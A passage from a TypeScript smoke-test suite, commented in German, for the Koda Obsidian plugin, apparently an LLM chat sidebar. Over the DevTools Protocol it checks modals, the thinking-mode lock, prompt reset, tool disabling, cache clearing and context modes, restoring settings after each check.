    const discard = await cdp.evaluate<{ modal: boolean; kept: number; before: number; titel: string; fremd: number }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const v = p.views()[0];
      const keep = p.settings.chatKeep;
      p.settings.chatKeep = 0;
      p.chatLog.push({ role: "user", content: "SMOKE-BEHALTEN" });
      v.renderLog();
      const before = p.chatLog.length;
      // .modal-container ist ein GETEILTER Ort — jedes Plugin kann dort ein Modal haben.
      // Deshalb erst sicherstellen, dass keines offen ist, und danach pruefen, dass das
      // gefundene wirklich Kodas ist. Ohne das klickt der Punkt im Zweifel den Abbrechen-
      // Knopf eines fremden Dialogs und meldet trotzdem gruen. (Gleiches Muster wie der
      // .view-action-Fehler in Punkt 11 und die geteilte .notice-Leiste, 2026-08-30.)
      const fremd = document.querySelectorAll(".modal-container").length;
      v.askNewChat();
      await new Promise((r) => setTimeout(r, 300));
      const container = [...document.querySelectorAll(".modal-container")].pop();
      const titel = container?.querySelector(".modal-title")?.textContent ?? "";
      const meins = /Gespräch verwerfen|Discard this conversation/.test(titel);
      const modal = meins ? container.querySelector(".modal-button-container") : null;
      const found = !!modal && fremd === 0;
      // Abbrechen ist der erste Knopf (Cancel links, UI-STANDARD §2).
      modal?.querySelector("button")?.click();
      await new Promise((r) => setTimeout(r, 300));
      const kept = p.chatLog.length;
      p.chatLog.pop();
      v.renderLog();
      p.settings.chatKeep = keep;
      return { modal: found, kept, before, titel, fremd };
    `);
    record(
      "12. „Neues Gespraech“ fragt nach, Abbruch laesst den Verlauf stehen",
      discard.modal && discard.kept === discard.before,
      discard.fremd > 0
        ? `${discard.fremd} fremde(s) Modal offen — Punkt nicht entscheidbar`
        : `Modal „${discard.titel}" · Verlauf ${discard.before} → ${discard.kept} Eintraege`,
    );

    // --- 13. Der dritte Zustand des Denk-Knopfs: gesperrt --------------------
    // Punkt 11 prueft das Umschalten; die inhaltlich interessante Zusicherung ist die SPERRE: Modelle wie gpt-oss/harmony lehnen
    // `reasoning_effort:"none"` ab, deshalb darf der Knopf dort kein Abschalten versprechen. Das ist ueber den Modell-NAMEN pruefbar,
    // weil `isAlwaysOnThinker` eine Namensheuristik ist — es braucht also kein solches Modell. Seit obsidian-kit 0.70.1 traegt der
    // Kit-Knopf den Zustand selbst (`locked`): `disabled`, aria-pressed „true“, Kit-Text „immer an“, und ein Klick ruft `setLevel` nie.
    //
    // ⚠️ Was er belegt: die Anzeige-Seite und dass Klick UND Befehl folgenlos bleiben. NICHT belegt ist die Request-Seite (dass gpt-oss
    // die Parameter wirklich ablehnt); die ist per Unit-Test fixiert (`effectiveSuppress`) und braucht ein echtes Modell.
    type KnopfLage = { da: boolean; text: string; wert: string; aria: string; disabled: boolean };
    const dritte = await cdp.evaluate<{ normalAus: KnopfLage; normalAn: KnopfLage; gesperrt: KnopfLage; vorBefehl: boolean; nachBefehl: boolean }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const v = p.views()[0];
      const warte = (ms) => new Promise((r) => setTimeout(r, ms));
      const lies = () => {
        const el = document.querySelector(".koda-root .okit-model-bar .okit-thinking-control select");
        return { da: !!el, text: el ? (el.options[el.selectedIndex]?.textContent ?? "") : "", wert: el?.value ?? "", aria: el?.getAttribute("aria-label") ?? "", disabled: !!el?.disabled };
      };
      // Das Modell steht in der Zeile; die Steuerung liest das gesendete (resolver.peek). Ein Name mit bekannter Familie, damit das Kit Stufen kennt.
      const url0 = p.settings.endpoints[0].url;
      const sende = async (m) => { p.settings.endpoints = [{ url: url0, model: m }]; p.resolver.invalidate(); v.syncModelBar(); await warte(300); };
      await sende("qwen3.6-27b");
      p.settings.suppressThinking = true;  v.syncModelBar(); await warte(200); const normalAus = lies();
      p.settings.suppressThinking = false; v.syncModelBar(); await warte(200); const normalAn = lies();
      // Ein Name, den isAlwaysOnThinker erkennt — das Modell muss nicht existieren.
      await sende("gpt-oss:20b");
      const gesperrt = lies();
      const vorBefehl = p.settings.suppressThinking;
      await app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":toggle-thinking")});
      await warte(500);
      const nachBefehl = p.settings.suppressThinking;
      return { normalAus, normalAn, gesperrt, vorBefehl, nachBefehl };
    `);
    record(
      "13. Denk-Dropdown der Modellzeile ist bei einem Modell, das sich nicht abschalten laesst, gesperrt (Kit-Feld locked), und der Befehl bleibt folgenlos",
      dritte.normalAus.da && !dritte.normalAus.disabled && !dritte.normalAn.disabled &&
        dritte.normalAus.wert === "off" && dritte.normalAn.wert === "medium" &&
        dritte.normalAn.text === "▄ Medium" && dritte.normalAus.text === "○ Off" &&
        dritte.gesperrt.disabled && /^● (Always on|Immer an)$/.test(dritte.gesperrt.text) &&
        dritte.vorBefehl === dritte.nachBefehl,
      `normal: „${dritte.normalAn.text}" / „${dritte.normalAus.text}" · gesperrt: „${dritte.gesperrt.text}" (disabled ${String(dritte.gesperrt.disabled)}) · Befehl folgenlos: ${String(dritte.vorBefehl === dritte.nachBefehl)}`,
    );

    // --- 108. Der Hinweis „denkt vermutlich immer“ am bedienbaren Knopf (Kit `hint`, seit obsidian-kit 0.71.0) ----
    // Die Entscheidung („rät der Name, dass das Modell immer denkt?“) trifft das Kit (`thinkToggleState`), der Text kommt aus dem Kit; Koda verdrahtet nur `hint`. Gemessen wird der Name des Knopfs
    // (Tooltip und aria-label): der Hinweis steht dort bei einem geratenen Modell in beiden Zuständen, der Knopf bleibt bedienbar und schreibt; bei einem Modell ohne Verdacht und bei gpt-oss fehlt er.
    const P108 = PUNKTE.find((n) => n.startsWith("108. "))!;
    const hinweis = await cdp.evaluate<{ ohne: string; ohneDa: boolean; gesperrt: string; deepseekDa: boolean }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const v = p.views()[0];
      const warte = (ms) => new Promise((r) => setTimeout(r, ms));
      const dd = () => document.querySelector(".koda-root .okit-model-bar .okit-thinking-control select");
      const name = () => dd()?.getAttribute("aria-label") ?? "";
      const url0 = p.settings.endpoints[0].url;
      const sende = async (m, suppress) => { p.settings.endpoints = [{ url: url0, model: m }]; p.settings.suppressThinking = suppress; p.resolver.invalidate(); v.syncModelBar(); await warte(400); };
      await sende("qwen3.6-27b", false);    const ohne = name(); const ohneDa = !!dd();
      await sende("gpt-oss:20b", false);    const gesperrt = name();
      // Ein Name ohne Familie auf einem Backend, das der Stub nicht erkennen laesst: das Kit kennt dort keine Stufen, also gibt es keine Denk-Steuerung (und keinen Hinweis).
      await sende("deepseek-r1:8b", false); const deepseekDa = !!dd();
      return { ohne, ohneDa, gesperrt, deepseekDa };
    `);
    const HINT = /probably always thinks|denkt vermutlich immer/;
    record(
      P108,
      hinweis.ohneDa && !HINT.test(hinweis.ohne) && !HINT.test(hinweis.gesperrt) && /Always on|Immer an|always thinks|denkt immer/.test(hinweis.gesperrt) && !hinweis.deepseekDa,
      `qwen3.6 (ohne Verdacht): Steuerung da ${String(hinweis.ohneDa)}, Hinweis „${hinweis.ohne.includes("probably") ? "ja" : "keiner"}“ · gpt-oss: „${hinweis.gesperrt}“ · deepseek-r1 ohne erkanntes Backend: Steuerung da ${String(hinweis.deepseekDa)} (soll nein; der Hinweis selbst steht im Unit-Test mit LM-Studio-Backend)`,
    );

    // --- 16. Reset stellt den Auslieferungsstand her -------------------------
    // Anweisung setzen (dieselbe Kette wie Punkt 3/4: Wert setzen, dann erst das Fenster
    // oeffnen), den rotate-ccw-Knopf mit clickReal druecken, danach pruefen: Override UND
    // Textarea leer, Platzhalter (die ausgelieferte Fassung) weiterhin da. Vorwert gesichert
    // und zurueckgeschrieben wie beim Thinking-Schalter (Punkt 13) — ein Abbruch darf keinen
    // fremden Prompt stehen lassen.
    const vorherPrompt = await cdp.evaluate<string>(`
      return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.systemPromptOverride;
    `);
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.systemPromptOverride = "SMOKE-EIGENE-ANWEISUNG";
        await p.saveSettings();
        app.setting.open();
        app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
        return true;
      `);
      // Das Fenster entsteht erst durch `open()` — vorher gibt es kein Target (wie Punkt 3).
      await new Promise((resolve) => setTimeout(resolve, 1200));

      let settings16: Cdp | null = null;
      try {
        settings16 = await attachTo("settings", port, vault);
        if (!settings16) {
          unmeasured("16. Zuruecksetzen stellt den Auslieferungsstand her", "Einstellungsfenster nicht gefunden");
        } else {
          await settings16.send("Page.bringToFront");
          await oeffneSeite(settings16, "agent");
          const vorKlick = await pollUntil<{ value: string }>(
            settings16,
            `
              const ta = document.querySelector("textarea.okit-sysprompt-textarea");
              return ta ? { value: ta.value } : null;
            `,
            8000,
          );
          if (vorKlick === null) {
            unmeasured("16. Zuruecksetzen stellt den Auslieferungsstand her", "Anweisungs-Textarea nicht gefunden");
          } else {
            const geklickt = await clickReal(
              settings16,
              `(() => {
                 const item = document.querySelector("textarea.okit-sysprompt-textarea")?.closest(".setting-item");
                 const kandidaten = item ? [...item.querySelectorAll("[aria-label]")] : [];
                 return kandidaten.find((el) => /Auf den mitgelieferten Prompt zurücksetzen|Reset to the shipped prompt/.test(el.getAttribute("aria-label") ?? "")) ?? null;
               })()`,
            );
            const leer = geklickt
              ? await pollUntil<boolean>(
                  cdp,
                  `return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.systemPromptOverride === "";`,
                  4000,
                )
              : null;
            // `pollUntil` bricht beim ersten wahrheitsfaehigen Wert ab, und ein Objekt ist immer wahr: ohne die Bedingung `value === ""`
            // lieferte der Poll sofort den Zwischenstand (Override schon leer, Textarea noch nicht neu gezeichnet — der Reset-Knopf zeichnet
            // erst nach `save().then(refresh)`). Gemessen als einmaliges Rot („danach: SMOKE-EIGENE-ANWEISUNG“, Override leer: true).
            const nachher = await pollUntil<{ value: string; placeholder: string }>(
              settings16,
              `
                const ta = document.querySelector("textarea.okit-sysprompt-textarea");
                if (!ta || ta.value !== "") return null;
                return { value: ta.value, placeholder: ta.placeholder };
              `,
              4000,
            );
            record(
              "16. Zuruecksetzen stellt den Auslieferungsstand her",
              vorKlick.value === "SMOKE-EIGENE-ANWEISUNG" && geklickt === true && leer === true && nachher !== null && nachher.value === "" && nachher.placeholder !== "",
              `vorher: „${vorKlick.value}" · geklickt: ${String(geklickt)} · Override leer: ${String(leer)} · danach: ${JSON.stringify(nachher)}`,
            );
          }
        }
      } finally {
        settings16?.close();
      }
    } finally {
      // Vorwert zurueck — auch wenn der Punkt oben abgebrochen ist. Sonst bleibt dem Nutzer
      // eine fremde SMOKE-Anweisung oder ein zu frueh geleerter eigener Prompt stehen.
      await cdp
        .evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.systemPromptOverride = ${JSON.stringify(vorherPrompt)};
          await p.saveSettings();
          return true;
        `)
        .catch(() => undefined);
      await schliesseEinstellungen(cdp).catch(() => undefined);
    }

    // --- 17. Ein abgeschaltetes Werkzeug wird nicht gesendet -----------------
    // Gemessen wird `plugin.currentToolNames()` — DIESELBE Methode, die `ask()` ruft, um die
    // Liste zu bauen; es gibt keinen zweiten Weg. Der Punkt misst damit die GESENDETE Liste,
    // nicht den Schalter, und braucht dafuer kein Modell. Die dritte Bedingung
    // (`wieder.includes`) ist kein Beiwerk: sie belegt, dass der Punkt seinen Gegenstand
    // wirklich bewegt hat — ohne sie waere eine Liste, die `write_note` nie enthielt, ebenso
    // gruen. Vorwert gesichert und zurueckgeschrieben wie bei Punkt 16/13.
    const vorherDisabled = await cdp.evaluate<string[]>(`
      return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.toolsDisabled;
    `);
    try {
      const mitAus = await cdp.evaluate<string[]>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.toolsDisabled = ["write_note"];
        await p.saveSettings();
        return p.currentToolNames();
      `);
      const wieder = await cdp.evaluate<string[]>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.toolsDisabled = ${JSON.stringify(vorherDisabled ?? [])};
        await p.saveSettings();
        return p.currentToolNames();
      `);
      record(
        "17. Abgeschaltetes Werkzeug wird nicht gesendet",
        !mitAus.includes("write_note") && mitAus.includes("read_note") && wieder.includes("write_note"),
        `aus: ${mitAus.join(", ")} · wieder: ${wieder.join(", ")}`,
      );
    } finally {
      await cdp
        .evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.toolsDisabled = ${JSON.stringify(vorherDisabled ?? [])};
          return p.saveSettings();
        `)
        .catch(() => undefined);
    }

    // --- 18. „Aktive Anweisung ansehen" zeigt Memory und Skills ---------------
    // `previewSystemPrompt()` ruft DIESELBE `buildSystemPrompt` wie `ask()` — kein Nachbau
    // (Spec E6, s. Kopfkommentar von prompt-modal.ts). Geprueft wird deshalb nicht die
    // Zusammensetzung selbst (das ist Sache der Unit-Tests fuer build.ts), sondern die
    // Modal-Naht: kommt der fertige Text im Feld `textarea.okit-show-text` (Kit `showText`, Text in `value`) an, und
    // traegt er beide Abschnitte, die der Staging-Vault ueber sein Fixture immer hat?
    await cdp.evaluate(`
      app.setting.open();
      app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
      return true;
    `);
    await new Promise((resolve) => setTimeout(resolve, 1200));

    let settings18: Cdp | null = null;
    try {
      settings18 = await attachTo("settings", port, vault);
      if (!settings18) {
        unmeasured("18. „Aktive Anweisung ansehen“ zeigt Memory und Skills", "Einstellungsfenster nicht gefunden");
      } else {
        await settings18.send("Page.bringToFront");
        await oeffneSeite(settings18, "agent");
        const knopfDa = await pollUntil<boolean>(
          settings18,
          `
            const btn = [...document.querySelectorAll("button")].find((b) => /Aktive Anweisung ansehen|Show active instructions/.test(b.textContent ?? ""));
            return !!btn;
          `,
          8000,
        );
        if (!knopfDa) {
          unmeasured("18. „Aktive Anweisung ansehen“ zeigt Memory und Skills", "Knopf nicht gefunden");
        } else {
          const geklickt = await clickReal(
            settings18,
            `[...document.querySelectorAll("button")].find((b) => /Aktive Anweisung ansehen|Show active instructions/.test(b.textContent ?? "")) ?? null`,
          );
          const gefunden = geklickt
            ? await pollEither<string>(
                cdp,
                settings18,
                `
                  const el = document.querySelector("textarea.okit-show-text");
                  const t = el ? el.value : "";
                  return t && t.trim() !== "" ? t : null;
                `,
                8000,
              )
            : null;
          const text = gefunden?.value ?? "";
          record(
            "18. „Aktive Anweisung ansehen“ zeigt Memory und Skills",
            geklickt === true && text.includes("## Memory") && text.includes("## Skills"),
            gefunden
              ? `Modal im ${gefunden.from === "a" ? "Hauptfenster" : "Einstellungsfenster"} · ${text.length} Zeichen · Memory: ${String(text.includes("## Memory"))} · Skills: ${String(text.includes("## Skills"))}`
              : "kein textarea.okit-show-text mit Text in einem der beiden Fenster",
          );
          // In welchem Fenster auch immer es entstand — auf beiden schliessen ist billiger
          // als vorher zu klaeren, in welchem es sicher steht.
          // `schliesseDialog` kennt beide Knopf-Formen (`.modal-close-button` bis 1.12, `.modal-header-button` ab 1.14.4).
          await schliesseDialog(cdp).catch(() => undefined);
          await schliesseDialog(settings18, { escapeRueckfall: false }).catch(() => undefined);
        }
      }
    } finally {
      settings18?.close();
      await schliesseEinstellungen(cdp).catch(() => undefined);
    }

    // --- 19. `hide()` verwirft den Modell-Cache ------------------------------
    // Der Kit-Vertrag verlangt `cache.clear()` beim SCHLIESSEN des Settings-Tabs
    // (`ModelListCache.clear`, src/vendor/kit/model-list-cache.ts). Der Aufruf steht seit
    // 2026-08-28 in `KodaSettingsTab.hide()` — gemessen hatte ihn nie jemand, und sein
    // Fehlen ist unsichtbar: der Cache haelt Promises je Endpunkt-URL und ueberlebt jeden
    // Tab-NEUAUFBAU bewusst. Ohne `clear()` bleibt ein einmal als „nicht erreichbar"
    // gemessener Endpunkt die RESTLICHE SITZUNG so stehen — wer seinen LLM-Server danach
    // startet und die Einstellungen neu oeffnet, saehe dauerhaft den alten Zustand.
    //
    // Dass das ueberhaupt cachebar ist, haengt an einer Eigenschaft von `probeModels`:
    // es wirft NICHT, sondern liefert `{ status, models: [] }`. Der Cache sieht also kein
    // abgelehntes Promise (das seinen Eintrag selbst verwirft), sondern ein erfolgreiches
    // mit `reachable: false` — und behaelt es.
    //
    // Gemessen wird in DREI Werten, nicht in zwei. Die mittlere Messung ist der Grund,
    // warum der Punkt etwas belegt: sie zeigt, dass der Cache ueberhaupt gegriffen hat.
    // Ohne sie waere „am Ende gruen" auch dann erreicht, wenn nie etwas gecacht wurde —
    // ein Punkt, der seinen Gegenstand nie beruehrt (dieselbe Falle wie beim Beleg-Test
    // mit erfundenem Namen, Lesson 2026-09-01).
    //
    //   A  Server tot, Tab frisch geoeffnet          -> gesperrt   (wird gecacht)
    //   B  Server LEBT wieder, nur Tab-Neuaufbau     -> gesperrt   (Cache haelt)
    //   C  Server lebt, Fenster zu und wieder auf    -> liste:2    (hide() hat geraeumt)
    let hidePunkt = "nicht gelaufen";
    let hideOk = false;
    let settings19: Cdp | null = null;
    try {
      const port19 = fake?.port;
      if (port19 === undefined) throw new Error("kein Fake-Endpunkt aus Punkt 3 vorhanden");
      const url19 = `http://127.0.0.1:${port19}`;
      await fake?.close();
      fake = null;

      const oeffneTab = async (): Promise<void> => {
        await cdp.evaluate(`
          app.setting.open();
          app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
          return true;
        `);
        await new Promise((resolve) => setTimeout(resolve, 1200));
      };
      // Gemessen wird der MODELL-PICKER der Zeile, nicht das Status-Icon — der erste
      // Anlauf dieses Punktes (2026-09-02) hat genau daran gemerkt, dass er am Falschen
      // mass: `.okit-ep-status` haengt an einer eigenen Probe, die der Baustein bei jedem
      // Zeilen-Render frisch faehrt und die deshalb NICHT ueber `ModelListCache` laeuft.
      // Der Cache speist `cache.load(listKey, …)` → `resolveModelChoice` → den Picker:
      // `reachable: false` ergibt `mode: "freetext"` (ein `<input>`), eine erreichbare
      // Liste ein `<select>`. Das ist die Anzeige, fuer die der `clear()`-Vertrag gilt.
      // Die erste Fassung war gruen-faehig ueber etwas anderes; gerettet hat sie die
      // Kontrollmessung B, die „Cache hat nicht gegriffen" meldete statt still zu bestehen.
      // ⚠️ Der Diskriminator ist `select.disabled`, NICHT select-gegen-input. Am 2026-09-02
      // an der laufenden App gemessen: ein toter Endpunkt rendert kein Freitextfeld, sondern
      // ein **gesperrtes** Dropdown mit einer einzigen Option („globales Modell (keins
      // gesetzt)") — `resolveModelChoice` liefert bei `reachable: false` mit erlaubter
      // Leer-Option `mode: "locked"`, und `renderModelPicker` setzt darauf `setDisabled(true)`.
      // Die Fassung davor prueft select-gegen-input und war deshalb dreimal „select": sie
      // konnte die Zustaende gar nicht unterscheiden.
      const pickerZeile0 = async (verbindung: Cdp): Promise<string | null> =>
        pollUntil<string>(
          verbindung,
          `
            const slot = document.querySelector(".okit-ep-row .okit-model-slot");
            if (!slot) return null;
            const sel = slot.querySelector("select");
            if (sel) return sel.disabled ? "gesperrt" : "liste:" + sel.options.length;
            if (slot.querySelector("input")) return "freitext";
            return null;
          `,
          12_000,
        );

      // Genau EINE Zeile, damit `rows[0]` eindeutig der geprobte Endpunkt ist.
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.endpoints = [{ url: ${JSON.stringify(url19)} }];
        await p.saveSettings();
        return true;
      `);
      await oeffneTab();
      settings19 = await attachTo("settings", port, vault);
      if (!settings19) throw new Error("Einstellungsfenster nicht gefunden");
      await settings19.send("Page.bringToFront");
      await oeffneSeite(settings19, "connection");
      const a = await pickerZeile0(settings19);

      // Server auf DEMSELBEN Port zurueckholen — die URL im Endpunkt bleibt unveraendert,
      // sonst waere der Cache-Schluessel ein anderer und der Punkt maesse nichts.
      fake = await startFakeEndpoint(port19);

      // B: Neuaufbau OHNE Schliessen. `update()` direkt auf dem aktiven Tab, weil ein
      // `openTabById` auf denselben Tab je nach Obsidian-Fassung `hide()` mitnehmen kann —
      // dann waere die Kontrolle stillschweigend derselbe Fall wie C.
      await cdp.evaluate(`app.setting.activeTab.update(); return true;`);
      await new Promise((resolve) => setTimeout(resolve, 800));
      const b = await pickerZeile0(settings19);

      // C: Fenster zu (das ist der `hide()`-Aufruf) und wieder auf.
      settings19.close();
      settings19 = null;
      await schliesseEinstellungen(cdp);
      await new Promise((resolve) => setTimeout(resolve, 600));
      await oeffneTab();
      settings19 = await attachTo("settings", port, vault);
      if (!settings19) throw new Error("Einstellungsfenster nach dem Wiederoeffnen nicht gefunden");
      await settings19.send("Page.bringToFront");
      await oeffneSeite(settings19, "connection");
      const c = await pickerZeile0(settings19);

      // C muss eine echte Liste zeigen: der Fake-Endpunkt meldet `smoke-model`, das Dropdown
      // traegt danach Leer-Option + Modell = 2 Optionen. „gesperrt" waere zu schwach —
      // ein entsperrtes, aber leeres Dropdown gaebe es bei erreichbarem Endpunkt ohne Liste.
      hideOk = a === "gesperrt" && b === "gesperrt" && c === "liste:2";
      hidePunkt =
        `Picker bei totem Server: ${a ?? "(keiner)"} · Server zurueck, nur Neuaufbau: ${b ?? "(keiner)"} · nach Schliessen+Oeffnen: ${c ?? "(keiner)"}` +
        (a === "gesperrt" && b !== "gesperrt" ? " — ⚠️ Cache hat nicht gegriffen, der Punkt belegt hide() dann NICHT" : "") +
        (a !== "gesperrt" ? " — ⚠️ toter Server wurde nicht als unerreichbar gelesen, Ausgangslage nicht hergestellt" : "");
    } catch (error) {
      hidePunkt = `Abbruch: ${errorMessage(error)}`;
    } finally {
      settings19?.close();
      await schliesseEinstellungen(cdp).catch(() => undefined);
    }
    record("19. `hide()` verwirft den Modell-Cache (toter Endpunkt bleibt nicht tot)", hideOk, hidePunkt);

    // --- 20. Arbeitsplatz-Block: aktive Notiz und Markierung aus der Sidebar heraus --------
    // Die offene Frage der Spec (E3): bleibt `editor.getSelection()` erhalten, wenn der Fokus ins
    // Eingabefeld wechselt? Gemessen, nicht angenommen. Drei Bedingungen: der aktive Leaf ist
    // Koda (sonst misst der Punkt nicht die Sidebar-Situation), der Block nennt die Notiz mit
    // Kopfdaten, und die Markierung steht drin. Kulisse und Leaf-Aufloesung: `SCENE_JS` oben.
    // Eigener try/catch/finally seit der Review-Runde vom 2026-09-02 (Punkt 4) — sonst haette
    // eine Ausnahme hier den Rest des Laufs mitgerissen, ohne dass dieser Punkt rot gemeldet
    // haette, UND den Modus mutiert zurueckgelassen.
    const vorherMode = await cdp.evaluate<string>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].contextMode;`);
    try {
      const punkt20 = await cdp.evaluate<{ aktivIstKoda: boolean; text: string; items: { source: string; path: string; chars: number }[] } | -1 | -2>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.setContextMode("workspace");
        ${SCENE_JS}
        document.querySelector(".koda-input")?.focus();
        await new Promise((r) => setTimeout(r, 300));
        const ctx = await p.currentContext();
        return {
          aktivIstKoda: app.workspace.activeLeaf?.view?.getViewType() === ${JSON.stringify(VIEW_TYPE)},
          text: ctx?.text ?? "",
          items: ctx?.items ?? [],
        };
      `);
      const sel20 = typeof punkt20 === "object" ? punkt20.items.find((i) => i.source === "selection") : undefined;
      record(
        "20. Arbeitsplatz-Block nennt aktive Notiz, Kopfdaten und Markierung — aus der Sidebar heraus",
        typeof punkt20 === "object" && punkt20.aktivIstKoda && punkt20.text.includes("Notes/Project plan.md") && punkt20.text.includes("status: active") && punkt20.text.includes("Model control") && sel20?.chars === 13,
        punkt20 === -2
          ? "Fixture-Notiz Notes/Project plan.md fehlt"
          : punkt20 === -1
            ? "Kulisse nicht hergestellt"
            : `aktiv ist Koda: ${String(punkt20.aktivIstKoda)} · Markierung: ${sel20 ? `${sel20.chars} Zeichen` : "fehlt"} · ${punkt20.text.split("\n")[1] ?? ""}`,
      );
    } catch (error) {
      unmeasured("20. Arbeitsplatz-Block nennt aktive Notiz, Kopfdaten und Markierung — aus der Sidebar heraus", `Abbruch: ${errorMessage(error)}`);
    } finally {
      await cdp.evaluate(`
        app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].setContextMode(${JSON.stringify(vorherMode)});
        return true;
      `).catch(() => undefined);
    }

    // --- 21. Modus Aus sendet nichts; Befehl und Dropdown sind EIN Zustand ---------------
    // Eigener try/catch/finally aus demselben Grund wie Punkt 20 (Review-Runde 2026-09-02,
    // Punkt 4): `vorherMode` von oben, nicht neu gelesen.
    try {
      const punkt21 = await cdp.evaluate<{ ausNull: boolean; dropdownNachBefehl: string; modeNachDropdown: string; anObjekt: boolean }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:context-mode-off`)});
        await new Promise((r) => setTimeout(r, 200));
        const ausNull = (await p.currentContext()) === null;
        const sel = document.querySelector(".koda-mode");
        const dropdownNachBefehl = sel ? sel.value : "(kein Dropdown)";
        if (sel) { sel.value = "workspace"; sel.dispatchEvent(new Event("change")); }
        await new Promise((r) => setTimeout(r, 200));
        return { ausNull, dropdownNachBefehl, modeNachDropdown: p.contextMode, anObjekt: (await p.currentContext()) !== null };
      `);
      record(
        "21. Modus Aus sendet keinen Kontext; Befehl und Dropdown schalten denselben Zustand",
        punkt21.ausNull && punkt21.dropdownNachBefehl === "off" && punkt21.modeNachDropdown === "workspace" && punkt21.anObjekt,
        `aus → null: ${String(punkt21.ausNull)} · Dropdown nach Befehl: ${punkt21.dropdownNachBefehl} · Modus nach Dropdown: ${punkt21.modeNachDropdown}`,
      );
    } catch (error) {
      unmeasured("21. Modus Aus sendet keinen Kontext; Befehl und Dropdown schalten denselben Zustand", `Abbruch: ${errorMessage(error)}`);
    } finally {
      await cdp.evaluate(`
        app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].setContextMode(${JSON.stringify(vorherMode)});
        return true;
      `).catch(() => undefined);
    }

    // --- 22. get_workspace und edit_active_note werden gesendet und sind abschaltbar --------
    const vorher22 = await cdp.evaluate<string[]>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.toolsDisabled;`);
    try {
      const an = await cdp.evaluate<string[]>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].currentToolNames();`);
      const aus = await cdp.evaluate<string[]>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.toolsDisabled = ["get_workspace", "edit_active_note"];
        await p.saveSettings();
        return p.currentToolNames();
      `);
      record(
        "22. get_workspace und edit_active_note stehen in der gesendeten Liste und sind abschaltbar",
        an.includes("get_workspace") && an.includes("edit_active_note") && !aus.includes("get_workspace") && !aus.includes("edit_active_note"),
        `an: ${an.join(", ")} · aus: ${aus.join(", ")}`,
      );
    } catch (error) {
      unmeasured("22. get_workspace und edit_active_note stehen in der gesendeten Liste und sind abschaltbar", `Abbruch: ${errorMessage(error)}`);
    } finally {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.toolsDisabled = ${JSON.stringify(vorher22 ?? [])};
        return p.saveSettings();
      `).catch(() => undefined);
    }

    // --- 23. edit_active_note: veraltete Markierung schreibt nicht; gueltige schreibt -------
    // Der Aufruf laeuft im Renderer als Promise (das Modal blockiert ihn), das Ergebnis landet in
    // window.__koda23. Erst die Gegenprobe (ohne Aenderung) belegt, dass der Punkt seinen
    // Gegenstand beruehrt — sonst waere „nichts geschrieben" auch bei kaputtem Werkzeug gruen.
    // Rueckschreibung im `finally` laeuft ueber den EDITOR, nicht `vault.modify()`: Letzteres
    // divergiert von einem offenen, ungespeicherten Editor-Puffer, und Obsidian fuehrt beide
    // Staende spaeter zu Artefakten zusammen — gemessen 2026-09-02 als `Model steeringl makes`
    // mit einer verschobenen Leerzeile. `original23` faellt deshalb weg: `FIXTURE_NOTE` oben
    // ist der bekannt gute Zustand, nichts, das dieser Lauf erst lesen muesste.
    let detail23 = "nicht gelaufen";
    let ok23 = false;
    try {
      const starte = async (ersatz: string): Promise<number> => {
        const idx = await cdp.evaluate<number>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          ${SCENE_JS}
          window.__koda23 = null;
          p.buildTools().run("edit_active_note", { path, mode: "replace_selection", text: ${JSON.stringify(ersatz)} }).then((r) => { window.__koda23 = r; });
          return idx;
        `);
        if (idx < 0) throw new Error(idx === -2 ? "Fixture-Notiz Notes/Project plan.md fehlt" : "Kulisse nicht hergestellt");
        const modal = await pollUntil<boolean>(cdp, `return !!document.querySelector(".modal-container .okit-change-review-modal, .okit-change-review-modal");`, 8000);
        if (!modal) throw new Error("Bestaetigungs-Modal erschien nicht");
        return idx;
      };
      const bestaetige = async (): Promise<unknown> => {
        await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button:last-child") ?? null`);
        return pollUntil<unknown>(cdp, `return window.__koda23;`, 8000);
      };
      // A: Markierung nach dem Aufruf verkleinern, dann bestaetigen → Fehler, Datei unveraendert.
      const idxA = await starte("Model steering");
      await cdp.evaluate(`app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor.setSelection({ line: ${idxA}, ch: 0 }, { line: ${idxA}, ch: 5 }); return true;`);
      const a = (await bestaetige()) as { ok: boolean; error?: string } | null;
